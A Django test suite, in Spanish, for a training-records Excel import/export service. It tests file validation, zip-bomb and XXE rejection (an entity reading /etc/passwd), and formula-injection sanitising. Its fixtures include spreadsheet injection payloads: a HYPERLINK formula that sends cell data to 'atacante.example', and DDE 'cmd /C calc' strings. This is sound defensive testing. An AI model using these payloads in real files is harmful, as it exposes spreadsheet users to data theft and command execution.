"""Seguridad y compatibilidad del Excel PIF (services/excel_pif.py)."""
import io
import re
import tempfile
import zipfile
from datetime import date
from decimal import Decimal
from pathlib import Path
from unittest.mock import patch

import openpyxl
from django.conf import settings
from django.contrib.auth.models import Permission, User
from django.core.files.uploadedfile import SimpleUploadedFile
from django.core.management import CommandError, call_command
from django.test import TestCase
from django.urls import reverse
from django.utils import timezone

from apps.catalogos.models import AreaFormacion, Facultad, Proveedor, Proyecto, TipoModalidad
from apps.costos.models import GastoCapacitacion
from apps.personas.models import MatriculaMatrizDocente, Persona

from .models import Capacitacion, Participacion
from .services import excel_pif

PLANTILLA_SINTETICA = settings.BASE_DIR.parent / 'docs' / 'plantillas' / 'plantilla_formaciones_sintetica.xlsx'
CONTENT_TYPE_XLSX = 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet'


def permisos(*codenames):
    return [Permission.objects.get(content_type__app_label=app, codename=codename)
            for app, codename in (c.split('.') for c in codenames)]


def libro_a_bytes(libro):
    salida = io.BytesIO()
    libro.save(salida)
    return salida.getvalue()


def libro_registro(filas):
    """Libro mínimo con la hoja «Registro»: encabezado oficial + filas de 24 columnas."""
    libro = openpyxl.Workbook()
    hoja = libro.active
    hoja.title = 'Registro'
    hoja.append(excel_pif.ENCABEZADOS_REGISTRO)
    for fila in filas:
        hoja.append(fila)
    return libro_a_bytes(libro)


def fila_registro(nombre='Evento Excel', **montos):
    fila = [''] * len(excel_pif.ENCABEZADOS_REGISTRO)
    fila[0] = 'Taller'
    fila[1] = 'No especificado'
    fila[4] = 'Virtual'
    fila[5] = nombre
    fila[7] = '2026-03-15'
    fila[9] = 8
    fila[13] = 'IGA004'
    fila[14] = 'Especialidad'
    for columna, valor in montos.items():
        fila[int(columna.removeprefix('col'))] = valor
    return fila


class ExcelPifBase(TestCase):
    @classmethod
    def setUpTestData(cls):
        # Catálogos existentes: la importación no necesita crear ninguno.
        cls.modalidad = TipoModalidad.objects.create(tipo='Taller', modalidad='Virtual')
        cls.area = AreaFormacion.objects.create(codigo='PIF-ESP', nombre='Especialidad')
        cls.proyecto = Proyecto.objects.create(codigo='IGA004', nombre='Proyecto IGA004',
                                               presupuesto_asignado=Decimal('2000.00'))
        cls.proveedor = Proveedor.objects.create(nombre='No especificado')
        cls.admin = User.objects.create_superuser('admin_excel')
        cls.importador = User.objects.create_user('importador_excel')
        cls.importador.user_permissions.add(*permisos('capacitaciones.add_capacitacion'))
        cls.lector = User.objects.create_user('lector_excel')
        cls.lector.user_permissions.add(*permisos('capacitaciones.view_capacitacion'))

    def importar(self, contenido, nombre='plantilla.xlsx', usuario=None):
        self.client.force_login(usuario or self.admin)
        archivo = SimpleUploadedFile(nombre, contenido, content_type=CONTENT_TYPE_XLSX)
        return self.client.post(reverse('capacitaciones:importar_excel_pif'), {'excel_file': archivo})

    def exportar(self, usuario=None):
        self.client.force_login(usuario or self.admin)
        response = self.client.get(reverse('capacitaciones:exportar_excel_pif'))
        self.assertEqual(response.status_code, 200)
        return response

    def crear_capacitacion(self, nombre='Capacitación base', **extra):
        datos = dict(
            codigo=f'CAP-T-{Capacitacion.objects.count() + 1:03d}', nombre=nombre,
            tipo_modalidad=self.modalidad, area_formacion=self.area, proyecto=self.proyecto,
            proveedor=self.proveedor, horas_duracion=12, fecha_inicio=date(2026, 3, 15),
            fecha_fin=date(2026, 3, 15), estado='Finalizada',
        )
        datos.update(extra)
        return Capacitacion.objects.create(**datos)


class CompatibilidadExcelPifTests(ExcelPifBase):
    def test_ida_y_vuelta_exportar_e_importar_sin_errores(self):
        cap = self.crear_capacitacion('Evento ida y vuelta')
        persona = Persona.objects.create(nombres='Ana', apellidos='Ruiz', codigo_empleado='EMP-RT-1',
                                         cargo_actual='Docente')
        Participacion.objects.create(capacitacion=cap, persona=persona)
        GastoCapacitacion.objects.create(capacitacion=cap, rubro='Materiales y Didácticos',
                                         monto_planificado=Decimal('45.50'),
                                         monto_ejecutado=Decimal('45.50'), estado='Ejecutado')

        exportado = self.exportar().content
        response = self.importar(exportado)

        self.assertEqual(response.status_code, 200, response.content)
        self.assertEqual(response.json()['imported_count'], 1)
        nueva = Capacitacion.objects.exclude(pk=cap.pk).get()
        self.assertEqual(nueva.nombre, 'Evento ida y vuelta')
        self.assertEqual(nueva.horas_duracion, 12)
        self.assertEqual(str(nueva.fecha_inicio), '2026-03-15')
        self.assertTrue(nueva.participaciones.filter(persona__nombres='Ana').exists())
        self.assertEqual(nueva.gastos.get(rubro='Materiales y Didácticos').monto_ejecutado, Decimal('45.50'))

    def test_plantilla_sintetica_se_importa(self):
        # Tarea 8b (D13-B): un código de proyecto no registrado ya no crea un proyecto con un
        # presupuesto inventado de 2000; la plantilla usa SYN001, que primero se rechaza entera.
        response = self.importar(PLANTILLA_SINTETICA.read_bytes(), nombre=PLANTILLA_SINTETICA.name)
        self.assertEqual(response.status_code, 400, response.content)
        self.assertIn('SYN001', response.json()['message'])
        self.assertFalse(Capacitacion.objects.exists())
        self.assertFalse(Proyecto.objects.filter(codigo='SYN001').exists())

        Proyecto.objects.create(codigo='SYN001', nombre='Proyecto sintético', presupuesto_asignado=Decimal('500.00'))
        response = self.importar(PLANTILLA_SINTETICA.read_bytes(), nombre=PLANTILLA_SINTETICA.name)

        self.assertEqual(response.status_code, 200, response.content)
        self.assertGreater(response.json()['imported_count'], 0)
        self.assertEqual(Capacitacion.objects.count(), response.json()['imported_count'])

    def test_exportar_sin_permiso_de_montos_conserva_las_7_columnas_vacias(self):
        cap = self.crear_capacitacion('Evento con gasto')
        GastoCapacitacion.objects.create(capacitacion=cap, rubro='Inscripción / Honorarios',
                                         monto_planificado=Decimal('300'), monto_ejecutado=Decimal('300'),
                                         estado='Ejecutado')

        hoja = openpyxl.load_workbook(io.BytesIO(self.exportar(self.lector).content))['Registro']

        encabezado = [celda.value for celda in hoja[1]]
        self.assertEqual(encabezado, excel_pif.ENCABEZADOS_REGISTRO)
        self.assertEqual(len(encabezado), 24)
        self.assertTrue(encabezado[15].startswith('COSTO PUBLICADO'))
        self.assertEqual(encabezado[21], 'TOTAL (USD)')
        self.assertEqual(encabezado[22], 'Comentarios/Observaciones')
        fila = [celda.value for celda in hoja[2]]
        self.assertEqual(fila[5], 'Evento con gasto')
        self.assertEqual(fila[15:22], [None] * 7)
        self.assertEqual(fila[23], 'Finalizada')

    def test_exportar_con_permiso_de_montos_los_escribe_en_su_columna(self):
        cap = self.crear_capacitacion('Evento con gasto')
        GastoCapacitacion.objects.create(capacitacion=cap, rubro='Inscripción / Honorarios',
                                         monto_planificado=Decimal('300'), monto_ejecutado=Decimal('300'),
                                         estado='Ejecutado')

        hoja = openpyxl.load_workbook(io.BytesIO(self.exportar().content))['Registro']

        fila = [celda.value for celda in hoja[2]]
        self.assertEqual(fila[16], 300)   # honorarios
        self.assertEqual(fila[21], 300)   # total

    def test_importar_montos_sin_permiso_de_costos_se_deniega_y_revierte(self):
        response = self.importar(libro_registro([fila_registro(col16=150)]), usuario=self.importador)

        self.assertEqual(response.status_code, 403)
        self.assertFalse(Capacitacion.objects.exists())


def zip_con(partes):
    salida = io.BytesIO()
    with zipfile.ZipFile(salida, 'w', compression=zipfile.ZIP_DEFLATED) as contenedor:
        for nombre, datos in partes.items():
            contenedor.writestr(nombre, datos)
    return salida.getvalue()


def modificar_parte(contenido_xlsx, parte, transformar):
    """Copia un .xlsx cambiando una parte interna (para fabricar archivos hostiles)."""
    origen = zipfile.ZipFile(io.BytesIO(contenido_xlsx))
    return zip_con({
        nombre: transformar(origen.read(nombre)) if nombre == parte else origen.read(nombre)
        for nombre in origen.namelist()
    })


class ValidacionEntradaExcelPifTests(ExcelPifBase):
    def assertRechazado(self, response, fragmento=None):
        self.assertEqual(response.status_code, 400, response.content)
        cuerpo = response.json()
        self.assertEqual(cuerpo['status'], 'error')
        if fragmento:
            self.assertIn(fragmento, cuerpo['message'])
        # Mensaje para el usuario, sin trazas ni nombres de excepciones o módulos internos.
        for interno in ('Traceback', 'zipfile', 'openpyxl', 'Error:', 'File "'):
            self.assertNotIn(interno, cuerpo['message'])
        self.assertFalse(Capacitacion.objects.exists())

    def test_pdf_renombrado_a_xlsx_responde_400(self):
        pdf = b'%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n'
        with self.assertLogs('apps.capacitaciones.views', level='WARNING'):
            response = self.importar(pdf, nombre='informe.xlsx')
        self.assertRechazado(response, 'no es un libro de Excel')

    def test_zip_sin_estructura_ooxml_responde_400(self):
        contenido = zip_con({'hola.txt': 'no soy un libro', 'xl/otra_cosa.xml': '<a/>'})
        with self.assertLogs('apps.capacitaciones.views', level='WARNING'):
            response = self.importar(contenido)
        self.assertRechazado(response, 'no es un libro de Excel')

    def test_zip_con_firma_pero_corrupto_responde_400(self):
        with self.assertLogs('apps.capacitaciones.views', level='WARNING'):
            response = self.importar(b'PK\x03\x04' + b'\x00' * 200)
        self.assertRechazado(response, 'no es un libro de Excel')

    def test_bomba_zip_responde_400_sin_descomprimir(self):
        # ~50 KB comprimidos que declaran más de 50 MB descomprimidos.
        relleno = b'\x00' * (excel_pif.MAX_BYTES_DESCOMPRIMIDOS + 1)
        original = zipfile.ZipFile(io.BytesIO(libro_registro([])))
        contenido = zip_con({**{nombre: original.read(nombre) for nombre in original.namelist()},
                             'xl/media/relleno.bin': relleno})
        self.assertLess(len(contenido), excel_pif.MAX_TAMANO_ARCHIVO)
        with patch('openpyxl.load_workbook') as abrir, \
                self.assertLogs('apps.capacitaciones.views', level='WARNING'):
            response = self.importar(contenido)
        self.assertRechazado(response, 'demasiado grande')
        abrir.assert_not_called()

    def test_demasiadas_filas_responde_400_antes_de_escribir(self):
        filas = [fila_registro(f'Evento {n}') for n in range(excel_pif.MAX_FILAS)]  # + encabezado
        with self.assertLogs('apps.capacitaciones.views', level='WARNING'):
            response = self.importar(libro_registro(filas))
        self.assertRechazado(response, f'máximo de {excel_pif.MAX_FILAS} filas')

    def test_filas_vacias_intermedias_tambien_cuentan_para_el_limite(self):
        libro = openpyxl.Workbook()
        libro.active.title = 'Registro'
        libro.active.append(excel_pif.ENCABEZADOS_REGISTRO)
        libro.active.cell(row=excel_pif.MAX_FILAS_RECORRIDAS + 10, column=1, value='Taller')
        with self.assertLogs('apps.capacitaciones.views', level='WARNING'):
            response = self.importar(libro_a_bytes(libro))
        self.assertRechazado(response, 'filas')

    def test_demasiadas_columnas_responde_400(self):
        libro = openpyxl.Workbook()
        libro.active.title = 'Registro'
        libro.active.append(excel_pif.ENCABEZADOS_REGISTRO)
        libro.active.cell(row=2, column=excel_pif.MAX_COLUMNAS + 1, value='x')
        with self.assertLogs('apps.capacitaciones.views', level='WARNING'):
            response = self.importar(libro_a_bytes(libro))
        self.assertRechazado(response, f'máximo de {excel_pif.MAX_COLUMNAS} columnas')

    def test_xml_con_entidades_se_rechaza_xxe(self):
        dtd = b'<!DOCTYPE worksheet [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        contenido = modificar_parte(
            libro_registro([fila_registro('&xxe;')]), 'xl/worksheets/sheet1.xml',
            lambda datos: dtd + datos.replace(b'&amp;xxe;', b'&xxe;'),
        )
        with self.assertLogs('apps.capacitaciones.views', level='WARNING'):
            response = self.importar(contenido)
        self.assertRechazado(response, 'plantilla PIF')

    def test_xml_truncado_responde_400_y_no_500(self):
        contenido = modificar_parte(libro_registro([fila_registro()]), 'xl/worksheets/sheet1.xml',
                                    lambda datos: datos[:len(datos) // 2])
        with self.assertLogs('apps.capacitaciones.views', level='WARNING'):
            response = self.importar(contenido)
        self.assertRechazado(response, 'plantilla PIF')

    def test_defusedxml_esta_activo_en_openpyxl(self):
        # Si alguien quita defusedxml de requirements.txt, esta prueba lo detecta.
        import openpyxl.xml
        self.assertTrue(openpyxl.xml.DEFUSEDXML)

    def test_el_libro_se_abre_en_modo_solo_lectura_y_sin_formulas(self):
        with patch('openpyxl.load_workbook', wraps=openpyxl.load_workbook) as abrir:
            response = self.importar(libro_registro([fila_registro()]))
        self.assertEqual(response.status_code, 200, response.content)
        self.assertEqual(abrir.call_args.kwargs, {'read_only': True, 'data_only': True})

    def test_fila_corta_sin_dimension_se_completa(self):
        # Libros generados por otras herramientas pueden omitir <dimension>.
        contenido = modificar_parte(
            libro_registro([fila_registro('Sin dimensión')[:15]]), 'xl/worksheets/sheet1.xml',
            lambda datos: re.sub(rb'<dimension ref="[^"]*"\s*/>', b'', datos),
        )
        response = self.importar(contenido)
        self.assertEqual(response.status_code, 200, response.content)
        self.assertEqual(Capacitacion.objects.get().nombre, 'Sin dimensión')


class ComandoMatrizExcelTests(TestCase):
    def test_pdf_renombrado_se_rechaza(self):
        with tempfile.TemporaryDirectory() as carpeta:
            ruta = Path(carpeta) / 'matriz.xlsx'
            ruta.write_bytes(b'%PDF-1.7\n%%EOF\n')
            with self.assertRaisesMessage(CommandError, 'no es un libro de Excel'):
                call_command('import_matriz_excel', file=str(ruta), stdout=io.StringIO())
        self.assertFalse(Persona.objects.exists())

    def test_plantilla_sintetica_se_importa(self):
        salida = io.StringIO()
        call_command('import_matriz_excel', file=str(PLANTILLA_SINTETICA), stdout=salida)
        self.assertIn('Importación finalizada', salida.getvalue())
        self.assertTrue(Persona.objects.exists())
        self.assertTrue(MatriculaMatrizDocente.objects.exists())


class SaneamientoSalidaExcelPifTests(ExcelPifBase):
    HOSTILES = {
        'nombre': '=HYPERLINK("http://atacante.example/?d="&A1,"Ver detalle")',
        'proveedor': '+cmd|" /C calc"!A0',
        'lugar': '-2+3+cmd|" /C calc"!A0',
        'observaciones': '@SUM(1+1)*cmd|" /C calc"!A0',
        'persona': '=1+1',
        'cargo': '\tDocente',
        'facultad': '\r=2+2',
    }

    def crear_capacitacion_hostil(self):
        h = self.HOSTILES
        proveedor = Proveedor.objects.create(nombre=h['proveedor'])
        cap = self.crear_capacitacion(h['nombre'], proveedor=proveedor, lugar_o_enlace=h['lugar'],
                                      observaciones=h['observaciones'])
        cap.facultades.add(Facultad.objects.create(codigo='HOST', nombre=h['facultad']))
        persona = Persona.objects.create(nombres=h['persona'], apellidos='Pérez',
                                         codigo_empleado='EMP-HOST', cargo_actual=h['cargo'])
        Participacion.objects.create(capacitacion=cap, persona=persona)
        GastoCapacitacion.objects.create(capacitacion=cap, rubro='Transporte / Pasajes',
                                         monto_planificado=Decimal('12.75'),
                                         monto_ejecutado=Decimal('12.75'), estado='Ejecutado')
        return cap

    def libro_exportado(self, usuario=None):
        return openpyxl.load_workbook(io.BytesIO(self.exportar(usuario).content))

    def test_sanitizar_celda_solo_cambia_textos_con_prefijo_de_formula(self):
        for texto in ('=A1', '+1', '-1', '@x', '\tx', '\rx'):
            self.assertEqual(excel_pif.sanitizar_celda(texto), "'" + texto)
        for valor in ('Taller', '', " 'ya citado", 'a=b', '2026-03-15', None, 0, -5, 12.5,
                      Decimal('-3.10'), date(2026, 3, 15)):
            self.assertEqual(excel_pif.sanitizar_celda(valor), valor)
            self.assertIs(type(excel_pif.sanitizar_celda(valor)), type(valor))

    def test_hyperlink_y_demas_formulas_se_exportan_como_texto(self):
        self.crear_capacitacion_hostil()

        libro = self.libro_exportado()

        for hoja in libro.worksheets:
            for fila in hoja.iter_rows():
                for celda in fila:
                    self.assertNotEqual(celda.data_type, 'f', f'{hoja.title}!{celda.coordinate}')
        fila = [celda for celda in libro['Registro'][2]]
        self.assertEqual(fila[5].value, "'" + self.HOSTILES['nombre'])
        self.assertEqual(fila[5].data_type, 's')
        self.assertEqual(fila[1].value, "'" + self.HOSTILES['proveedor'])
        self.assertEqual(fila[6].value, "'" + self.HOSTILES['lugar'])
        self.assertEqual(fila[10].value, "'" + self.HOSTILES['persona'] + ' Pérez')
        self.assertEqual(fila[11].value, "'" + self.HOSTILES['cargo'])
        # Al releer, el analizador XML normaliza \r a \n; lo que importa es el apóstrofo inicial.
        self.assertEqual(fila[12].value, "'" + self.HOSTILES['facultad'].replace('\r', '\n'))
        self.assertEqual(fila[22].value, "'" + self.HOSTILES['observaciones'])
        participante = [celda.value for celda in libro['Participantes Normalizados'][2]]
        self.assertEqual(participante[2], "'" + self.HOSTILES['nombre'])
        self.assertEqual(participante[4], "'" + self.HOSTILES['persona'] + ' Pérez')

    def test_numeros_y_fechas_quedan_intactos(self):
        self.crear_capacitacion_hostil()

        libro = self.libro_exportado()

        fila = libro['Registro'][2]
        self.assertEqual(fila[7].value, '2026-03-15')          # fecha: mismo texto ISO
        self.assertEqual((fila[9].value, fila[9].data_type), (12, 'n'))      # horas
        self.assertEqual((fila[19].value, fila[19].data_type), (12.75, 'n'))  # transporte
        self.assertEqual((fila[21].value, fila[21].data_type), (12.75, 'n'))  # total
        self.assertEqual(fila[19].number_format, excel_pif.USD_EXCEL_FORMAT)
        self.assertEqual(fila[13].value, 'IGA004')
        participante = libro['Participantes Normalizados'][2]
        self.assertEqual(participante[3].value, '2026-03-15')
        self.assertEqual((participante[6].value, participante[6].data_type), (12, 'n'))

    def test_sin_permiso_de_montos_las_columnas_siguen_vacias_y_saneadas(self):
        self.crear_capacitacion_hostil()

        fila = [celda.value for celda in self.libro_exportado(self.lector)['Registro'][2]]

        self.assertEqual(len(fila), 24)
        self.assertEqual(fila[15:22], [None] * 7)
        self.assertEqual(fila[5], "'" + self.HOSTILES['nombre'])
        self.assertEqual(fila[22], "'" + self.HOSTILES['observaciones'])

    def test_ida_y_vuelta_con_textos_hostiles_importa_sin_errores(self):
        original = self.crear_capacitacion_hostil()

        response = self.importar(self.exportar().content)

        self.assertEqual(response.status_code, 200, response.content)
        self.assertEqual(response.json()['imported_count'], 1)
        # La importación quita el apóstrofo que añadió la exportación.
        self.assertEqual(Capacitacion.objects.filter(nombre=self.HOSTILES['nombre']).count(), 2)
        importada = Capacitacion.objects.exclude(pk=original.pk).get()
        self.assertEqual(importada.proveedor.nombre, self.HOSTILES['proveedor'])
        self.assertEqual(importada.lugar_o_enlace, self.HOSTILES['lugar'])
        self.assertTrue(importada.participaciones.filter(persona__nombres=self.HOSTILES['persona']).exists())

    def test_desanitizar_celda_quita_solo_el_apostrofo_de_la_exportacion(self):
        for texto in ('=A1', '+1', '-1', '@x', '\tx', '\rx', '=HYPERLINK("http://x","y")'):
            self.assertEqual(excel_pif.desanitizar_celda(excel_pif.sanitizar_celda(texto)), texto)
            self.assertEqual(excel_pif.desanitizar_celda("'" + texto), texto)
        for valor in ("'Taller'", "'", "''=A1", "'a=b", 'Taller', '', None, 7, -2.5, Decimal('-1'),
                      date(2026, 3, 15)):
            self.assertEqual(excel_pif.desanitizar_celda(valor), valor)

    def test_ida_y_vuelta_hyperlink_queda_exacto_en_la_base_y_vuelve_a_salir_protegido(self):
        nombre = '=HYPERLINK("http://atacante.example/?d="&A1,"Ver detalle")'
        self.crear_capacitacion(nombre)

        exportado = self.exportar().content
        primera = openpyxl.load_workbook(io.BytesIO(exportado))['Registro']['F2']
        self.assertEqual((primera.value, primera.data_type), ("'" + nombre, 's'))

        Capacitacion.objects.all().delete()
        response = self.importar(exportado)
        self.assertEqual(response.status_code, 200, response.content)
        self.assertEqual(Capacitacion.objects.get().nombre, nombre)

        segunda = self.libro_exportado()['Registro']['F2']
        self.assertEqual((segunda.value, segunda.data_type), ("'" + nombre, 's'))

    def test_texto_normal_que_empieza_por_apostrofo_no_cambia(self):
        self.crear_capacitacion("'Taller'")

        exportado = self.exportar().content
        celda = openpyxl.load_workbook(io.BytesIO(exportado))['Registro']['F2']
        self.assertEqual((celda.value, celda.data_type), ("'Taller'", 's'))

        Capacitacion.objects.all().delete()
        response = self.importar(exportado)
        self.assertEqual(response.status_code, 200, response.content)
        self.assertEqual(Capacitacion.objects.get().nombre, "'Taller'")


class ExportarPorAnioTests(ExcelPifBase):
    def setUp(self):
        self.actual = timezone.localdate().year
        self.anterior = self.actual - 1
        self.este_anio = [self.crear_capacitacion(f'Evento actual {n}', fecha_inicio=date(self.actual, 3, n + 1),
                                                  fecha_fin=date(self.actual, 3, n + 1)) for n in range(2)]
        self.otro_anio = [self.crear_capacitacion(f'Evento anterior {n}', fecha_inicio=date(self.anterior, 5, n + 1),
                                                  fecha_fin=date(self.anterior, 5, n + 1)) for n in range(3)]
        persona = Persona.objects.create(nombres='Eva', apellidos='Sosa', codigo_empleado='EMP-ANIO')
        Participacion.objects.create(capacitacion=self.otro_anio[0], persona=persona)

    def exportar_con(self, **consulta):
        self.client.force_login(self.admin)
        response = self.client.get(reverse('capacitaciones:exportar_excel_pif'), consulta)
        self.assertEqual(response.status_code, 200)
        return response

    @staticmethod
    def nombres(response, hoja='Registro', columna=5):
        libro = openpyxl.load_workbook(io.BytesIO(response.content))
        return {fila[columna] for fila in libro[hoja].iter_rows(min_row=2, values_only=True)}

    def test_con_anio_solo_trae_ese_anio(self):
        response = self.exportar_con(anio=str(self.anterior))

        self.assertEqual(self.nombres(response), {c.nombre for c in self.otro_anio})
        self.assertEqual(self.nombres(response, 'Participantes Normalizados', 2), {self.otro_anio[0].nombre})
        self.assertIn(f'Reporte_Registro_Capacitaciones_UGB_{self.anterior}.xlsx',
                      response['Content-Disposition'])

    def test_sin_anio_trae_todo_como_antes(self):
        response = self.exportar_con()

        self.assertEqual(self.nombres(response), {c.nombre for c in self.este_anio + self.otro_anio})
        self.assertIn('filename="Reporte_Registro_Capacitaciones_UGB.xlsx"', response['Content-Disposition'])

    def test_todos_o_anio_invalido_trae_todo_sin_error(self):
        for valor in ('todos', 'abc', '', '2026.5', '0', '99999', '-1'):
            with self.subTest(anio=valor):
                response = self.exportar_con(anio=valor)
                self.assertEqual(len(self.nombres(response)), 5)

    def test_el_filtro_no_cambia_columnas_ni_saneamiento(self):
        hostil = self.crear_capacitacion('=HYPERLINK("http://x","y")', fecha_inicio=date(self.anterior, 6, 1),
                                         fecha_fin=date(self.anterior, 6, 1))

        libro = openpyxl.load_workbook(io.BytesIO(self.exportar_con(anio=str(self.anterior)).content))

        hoja = libro['Registro']
        self.assertEqual([c.value for c in hoja[1]], excel_pif.ENCABEZADOS_REGISTRO)
        celdas = [fila[5] for fila in hoja.iter_rows(min_row=2)]
        hostiles = [c for c in celdas if c.value == "'" + hostil.nombre]
        self.assertEqual(len(hostiles), 1)
        self.assertEqual(hostiles[0].data_type, 's')

    def test_ida_y_vuelta_exportar_anio_e_importar(self):
        exportado = self.exportar_con(anio=str(self.anterior)).content
        existentes = set(Capacitacion.objects.values_list('pk', flat=True))

        response = self.importar(exportado)

        self.assertEqual(response.status_code, 200, response.content)
        self.assertEqual(response.json()['imported_count'], 3)
        importadas = Capacitacion.objects.exclude(pk__in=existentes)
        self.assertEqual({c.nombre for c in importadas}, {c.nombre for c in self.otro_anio})
        self.assertEqual({c.fecha_inicio.year for c in importadas}, {self.anterior})

    def test_el_boton_de_la_consola_envia_el_anio_elegido(self):
        self.client.force_login(self.admin)
        url_exportar = reverse('capacitaciones:exportar_excel_pif')
        consola = reverse('capacitaciones:sistema_gestion')

        self.assertContains(self.client.get(consola), f'"{url_exportar}?anio={self.actual}"')
        self.assertContains(self.client.get(consola, {'anio': str(self.anterior)}),
                            f'"{url_exportar}?anio={self.anterior}"')
        self.assertContains(self.client.get(consola, {'anio': 'todos'}), f'"{url_exportar}?anio=todos"')
